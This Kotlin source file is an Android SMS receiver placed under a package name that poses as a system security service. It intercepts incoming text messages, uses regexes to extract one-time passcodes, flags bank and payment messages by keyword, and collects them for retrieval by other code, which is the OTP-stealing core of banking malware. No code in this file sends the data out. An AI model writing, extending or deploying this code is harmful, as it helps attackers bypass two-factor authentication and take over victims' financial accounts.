package com.android.security.services.system

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony

class SmsReceiver : BroadcastReceiver() {
    companion object {
        private val OTP_PATTERNS = listOf(
            Regex("(?:OTP|otp|인증번호|verification|code|auth).*?(\\d{4,8})"),
            Regex("(\\d{4,8})(?:.*?(?:OTP|otp|인증번호|verification|code|auth))"),
            Regex("(?<!\\d)(\\d{6})(?!\\d)"),
        )
        private val FINANCIAL_KEYWORDS = listOf(
            "bank", "transfer", "payment", "card", "credit", "debit",
            "account", "balance", "transaction", "otp", "auth",
            "verification", "login", "password", "pin", "code"
        )
        private val capturedMessages = mutableListOf<SmsData>()

        data class SmsData(
            val sender: String,
            val message: String,
            val otp: String?,
            val isFinancial: Boolean,
            val timestamp: Long = System.currentTimeMillis()
        )

        fun getCaptured(): List<SmsData> = capturedMessages.toList()
        fun clear() { capturedMessages.clear() }
    }

    override fun onReceive(context: Context?, intent: Intent?) {
        if (intent?.action != Telephony.Sms.Intents.SMS_RECEIVED_ACTION) return
        val messages = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        for (sms in messages) {
            val sender = sms.displayOriginatingAddress ?: "unknown"
            val body = sms.messageBody ?: continue
            val otp = extractOtp(body)
            val isFinancial = isFinancialMessage(body)
            if (otp != null || isFinancial) {
                val data = SmsData(sender, body, otp, isFinancial)
                capturedMessages.add(data)
            }
        }
    }

    private fun extractOtp(message: String): String? {
        for (pattern in OTP_PATTERNS) {
            pattern.find(message)?.let {
                val candidate = it.groupValues.getOrNull(1) ?: it.groupValues.getOrNull(0)
                if (candidate != null && candidate.all { c -> c.isDigit() }) return candidate
            }
        }
        return null
    }

    private fun isFinancialMessage(message: String): Boolean {
        val lower = message.lowercase()
        return FINANCIAL_KEYWORDS.any { lower.contains(it) }
    }
}
